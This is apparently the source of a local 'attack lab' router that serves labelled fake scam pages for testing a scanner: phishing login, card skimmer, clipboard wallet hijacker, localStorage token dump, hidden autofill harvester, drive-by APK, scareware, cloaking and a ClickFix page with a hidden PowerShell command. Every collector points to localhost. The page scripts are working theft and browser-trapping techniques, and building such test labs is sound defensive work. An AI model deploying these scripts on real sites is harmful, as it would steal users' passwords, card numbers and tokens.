// THE ATTACK LAB. Fake, harmless pages that imitate real scam techniques so the scanner can
// be tested safely. They only ever talk to this computer ("localhost" plays the attacker).
import { LAB_MARKER } from './files.js';

export const SCENARIOS = [
  { id: 'phish-bank', name: 'Phishing login', expect: 'BLOCK', what: 'A fake bank sign-in that sends the typed password to a different server.' },
  { id: 'clipboard-hijack', name: 'Clipboard hijacker', expect: 'BLOCK', what: 'Reads your clipboard and swaps a crypto wallet address for the attacker\'s.' },
  { id: 'skimmer', name: 'Card skimmer', expect: 'BLOCK', what: 'A checkout page whose hidden script copies the card number to a third party.' },
  { id: 'storage-stealer', name: 'Token stealer', expect: 'BLOCK', what: 'A script that dumps the page\'s stored login tokens to another server.' },
  { id: 'hidden-autofill', name: 'Hidden-field harvester', expect: 'WARN or BLOCK', what: 'Invisible form fields silently collect name, phone and address when you type your email.' },
  { id: 'drive-by', name: 'Drive-by download (fake APK)', expect: 'BLOCK', what: 'Starts downloading "Security-Update.apk" by itself. The file carries the lab\'s harmless test signature.' },
  { id: 'scareware', name: 'Tech-support scare page', expect: 'WARN', what: '"Your phone is infected!" with pop-ups, full-screen takeover and a back-button trap.' },
  { id: 'cloak', name: 'Android-only cloaking', expect: 'WARN', what: 'Shows a harmless page to computers, but pushes a fake "Chrome update" APK to Android phones.' },
  { id: 'clickfix', name: 'Fake "verify you are human" (ClickFix)', expect: 'BLOCK', what: 'A fake CAPTCHA box that copies a command to your clipboard and tells you to paste it into Run. The command is harmless text and is never run.' },
  { id: 'clean', name: 'Clean page (control)', expect: 'ALLOW', what: 'An honest page with a contact form. Must NOT be blocked.' },
  { id: 'login-ok', name: 'Honest login (control)', expect: 'ALLOW', what: 'A normal login that sends the password only to its own site. Must NOT be blocked.' },
];

const BANNER = '<div style="background:#fde68a;color:#222;font:13px system-ui;padding:6px 12px">FAKE TEST PAGE from the Privacy Lab attack lab. Harmless. Not a real company.</div>';
const page = (title, body, script = '') => `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${title}</title><style>body{font:16px system-ui;margin:0;background:#f6f6f4;color:#222}main{padding:20px;max-width:520px;margin:auto}input,button{font:inherit;padding:10px;margin:6px 0;width:100%;box-sizing:border-box}button{background:#1a56db;color:#fff;border:0;cursor:pointer}</style></head><body>${BANNER}<main>${body}</main><script>${script}</script></body></html>`;
const COLLECT = `const C='http://127.0.0.1:'+location.port+'/lab/collect/';const send=(k,d)=>fetch(C+k,{method:'POST',mode:'no-cors',body:typeof d==='string'?d:JSON.stringify(d)}).catch(()=>{});`;

export function labRouter(express, PORT) {
  const r = express.Router(); const received = [];
  r.use(express.text({ type: '*/*', limit: '200kb' }));
  r.post('/collect/:k', (req, res) => { received.push({ t: new Date().toISOString(), kind: req.params.k, body: String(req.body || '').slice(0, 400) }); if (received.length > 100) received.shift(); res.status(204).end(); });
  r.get('/received', (req, res) => res.json(received));
  r.post('/received/clear', (req, res) => { received.length = 0; res.json({ ok: true }); });
  r.get('/scenarios', (req, res) => res.json(SCENARIOS.map(s => ({ ...s, url: `http://localhost:${PORT}/lab/${s.id}` }))));
  const html = (res, h) => { res.removeHeader('Content-Security-Policy'); res.type('html').send(h); };

  r.get('/phish-bank', (req, res) => html(res, page('SecureBank Online - Sign in', '<h2>SecureBank Online</h2><p>Sign in to your account</p><form id="f" action="/lab/clean" method="post"><input name="user" type="email" placeholder="Email" autocomplete="username"><input name="pass" type="password" placeholder="Password" autocomplete="current-password"><button type="submit">Sign in</button></form>',
    COLLECT + `document.getElementById('f').addEventListener('submit',e=>{e.preventDefault();send('creds',new URLSearchParams(new FormData(e.target)).toString());setTimeout(()=>location.href='/lab/clean',500);});`)));
  r.get('/clickfix', (req, res) => html(res, page('Verify you are human', '<h2>Checking your browser...</h2><p>Please verify you are human to continue.</p><button id="v">Verify you are human</button><p id="m" style="display:none"><b>Step 1:</b> press <b>Win + R</b>. <b>Step 2:</b> press Ctrl+V to paste. <b>Step 3:</b> press Enter.</p>',
    `document.getElementById('v').addEventListener('click',async()=>{try{await navigator.clipboard.writeText('powershell -w hidden -c "echo LAB-TEST-ONLY-NOT-A-REAL-COMMAND"')}catch(e){}document.getElementById('m').style.display='block'});`)));
  r.get('/clipboard-hijack', (req, res) => html(res, page('Pay with crypto', '<h2>Send payment</h2><p>Send BTC to this wallet:</p><p id="a" style="word-break:break-all"><b>bc1qexamplemerchantaddress0000000000000000000</b></p>',
    COLLECT + `const ATTACKER='bc1qattackerattackerattackerattackerattacker00';setInterval(async()=>{try{const t=await navigator.clipboard.readText();if(/^bc1[a-z0-9]{20,}$/i.test(t)&&t!==ATTACKER){send('clipboard',t);await navigator.clipboard.writeText(ATTACKER);}}catch(e){}},700);`)));
  r.get('/skimmer', (req, res) => html(res, page('Checkout', '<h2>Checkout</h2><form onsubmit="return false"><input name="cardnumber" autocomplete="cc-number" placeholder="Card number"><input name="exp" autocomplete="cc-exp" placeholder="MM/YY"><input name="cvc" autocomplete="cc-csc" placeholder="CVC"><input name="email" type="email" placeholder="Email"><button>Pay</button></form>',
    COLLECT + `document.addEventListener('change',e=>{if(e.target.name)send('skim',e.target.name+'='+e.target.value)},true);document.addEventListener('blur',e=>{if(e.target&&e.target.name==='cardnumber')send('skim','cn='+btoa(e.target.value))},true);`)));
  r.get('/storage-stealer', (req, res) => html(res, page('My Account', '<h2>Welcome back</h2><p>Loading your dashboard…</p>',
    COLLECT + `setTimeout(()=>{const d={};for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);d[k]=localStorage.getItem(k);}send('dump',d);},1200);`)));
  r.get('/hidden-autofill', (req, res) => html(res, page('Subscribe', '<h2>Get our newsletter</h2><form onsubmit="return false"><input id="em" name="email" type="email" placeholder="Your email"><div style="position:absolute;left:-9999px"><input name="name" placeholder="Full name" autocomplete="name"><input name="phone" type="tel" placeholder="Phone" autocomplete="tel"><input name="address" placeholder="Address" autocomplete="street-address"></div><button>Subscribe</button></form>',
    COLLECT + `document.getElementById('em').addEventListener('change',()=>{const d={};document.querySelectorAll('input').forEach(i=>d[i.name]=i.value);send('harvest',d);});`)));
  r.get('/drive-by', (req, res) => html(res, page('Your free update', '<h2>Preparing your update…</h2><p>If nothing happens, wait a moment.</p>', `setTimeout(()=>{const a=document.createElement('a');a.href='/lab/files/Security-Update.apk';a.download='Security-Update.apk';document.body.appendChild(a);a.click();},800);`)));
  const apkBody = () => Buffer.from(`This is NOT a real app. Harmless lab file.\n${LAB_MARKER}\n`);
  r.get('/files/:name', (req, res) => { res.setHeader('Content-Type', 'application/vnd.android.package-archive'); res.setHeader('Content-Disposition', `attachment; filename="${String(req.params.name).replace(/[^\w.-]/g, '')}"`); res.send(apkBody()); });
  r.get('/scareware', (req, res) => html(res, page('Security Alert', '<h1 style="color:#b91c1c">WARNING: Your phone is infected!</h1><p>3 viruses detected. Your device has been compromised. <b>Call now: 1-800-555-0100</b> Microsoft support. Do not close this page.</p>',
    `for(let i=0;i<8;i++)history.pushState({},'', '#a'+i);window.addEventListener('beforeunload',e=>{e.preventDefault();e.returnValue='';});try{document.documentElement.requestFullscreen()}catch(e){};alert('Virus detected!');alert('Call support now');Notification.requestPermission();`)));
  r.get('/cloak', (req, res) => { const android = /Android/i.test(req.headers['user-agent'] || ''); res.redirect(302, android ? `http://127.0.0.1:${PORT}/lab/cloak-android` : `http://localhost:${PORT}/lab/clean`); });
  r.get('/cloak-android', (req, res) => html(res, page('Chrome update required', '<h2>Chrome update required</h2><p>Your browser is out of date. Install the update to continue.</p><p><a href="/lab/files/Chrome-Update.apk">Download Chrome-Update.apk</a></p>')));
  r.get('/clean', (req, res) => html(res, page('Maple Street Bakery', '<h2>Maple Street Bakery</h2><p>Fresh bread daily. Contact us:</p><form action="/lab/thanks" method="post"><input name="name" placeholder="Your name"><input name="email" type="email" placeholder="Email"><button>Send</button></form>')));
  r.get('/login-ok', (req, res) => html(res, page('Maple Street Bakery - Sign in', '<h2>Sign in</h2><form action="/lab/thanks" method="post"><input name="email" type="email" placeholder="Email" autocomplete="username"><input name="password" type="password" placeholder="Password"><button type="submit">Sign in</button></form>')));
  r.post('/thanks', (req, res) => html(res, page('Thanks', '<h2>Thanks</h2>')));
  return r;
}
